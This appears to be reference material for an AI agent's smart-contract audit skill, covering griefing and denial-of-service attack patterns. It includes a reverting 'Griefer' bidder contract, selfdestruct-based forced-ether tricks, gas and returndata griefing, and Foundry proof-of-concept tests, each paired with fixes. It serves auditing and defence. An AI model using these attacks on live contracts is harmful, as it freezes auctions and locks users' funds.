# mev_frontrunning_dos: part b griefing and denial of se

Reference material for the `mev_frontrunning_dos` skill, moved out of SKILL.md unchanged.

## Part B: Griefing and Denial of Service (continued)
### Exploitation shapes

**Unbounded loop.** Attacker registers N cheap entries (or donates dust to many accounts); the
distribution/settlement/`withdrawAll` loop exceeds what one transaction can use (on Ethereum
16,777,216 gas since EIP-7825, December 2025; other chains differ, check the chain's limit). PoC: loop
`for (i < N) p.join()` from many addresses (`vm.addr(i)`), then show the victim call fails with exactly
that budget, `p.withdrawAll{gas: 16_777_216}()`, and succeeds with a small N as the control.

**Push-payment revert.**
```solidity
contract Griefer { receive() external payable { revert(); } function bid() external payable { auction.bid{value: msg.value}(); } }
// auction: refunds previous bidder with require(prev.send(amount)). Griefer is highest bidder forever.
```
Fix: pull-over-push (`mapping(address=>uint) credits; withdraw()`), or `try`/ignore failure on refund.

**Forced ether.** `selfdestruct(payable(target))` still transfers the full balance after Dencun
(EIP-6780 only stops code/storage deletion for pre-existing contracts); also coinbase rewards and
pre-computed-address deposits. PoC: `vm.deal(address(target), target.balance + 1)` simulates it.
Invariant to break: `require(balance == totalDeposits)` in `withdraw`/`finalize`.

**63/64 and gas griefing.**
- Callee-side: relayer calls `target.call{gas: g}(data)` and records "executed"; attacker supplies
  just enough gas for the outer to finish while the inner (target) runs out: the user's meta-tx is
  consumed but failed. Fix: require `gasleft() >= g * 64/63 + overhead` before the call (EIP-150 pattern; OpenZeppelin `Address` helpers and 4337 do this).
- Caller-side: callee returns/reverts with a huge payload to burn the caller's memory-copy gas
  (**returndata bomb**), even when the caller ignores the data. A high-level call or `(bool ok, bytes memory d) = t.call(..)` copies
  the whole returndata; `(bool ok,) = t.call(..)` is safe in recent compilers, high-level calls with decoded returns are not. Use assembly with a returndata cap (`ExcessivelySafeCall`, Solady `LibCall`), or low-level `call` with `0` output size in assembly.

**Dust / zero-amount griefing.** Anyone can send 1 wei or 0 tokens to a victim's position
(`transfer(victim, 1)`) to reset a lockup timer, add a stake entry to an unbounded list, change a
nonce, or break `balance == recorded` invariants. Also minimum-deposit checks bypassed with dust to
create cheap entries. Check hooks that update "last activity" on incoming transfers.

**Block stuffing / timing DoS.** Rarely profitable except on very high-value timed games (last-bid
auctions, liveness-based exits); mention only with numbers.

**Gas token/refund and `gasleft`-based tricks** on L2s: L2 gas accounting for calldata differs; a loop that passes on L1 may fail on an L2 (or the reverse). Test with the chain's real RPC fork.

### Foundry PoC (DoS)

```solidity
function test_dos_unboundedLoop() public {
    for (uint256 i; i < 5000; i++) { address u = address(uint160(i + 1000)); vm.prank(u); p.register{value: MIN}(); }
    vm.prank(user);
    vm.expectRevert();                       // out of gas at the per-transaction cap (EIP-7825)
    p.distribute{gas: 16_777_216}();
}
function test_dos_pushRevert() public {
    Griefer g = new Griefer(p);  vm.deal(address(g), 1 ether); g.bid();
    vm.prank(honest); vm.expectRevert(); p.bid{value: 2 ether}();   // cannot outbid: refund to g reverts
}
function test_dos_forcedEther() public {
    new Forcer{value: 1 wei}(payable(address(p)));                  // constructor selfdestructs to p
    vm.expectRevert(); p.finalize();                                // strict equality on balance
}
```
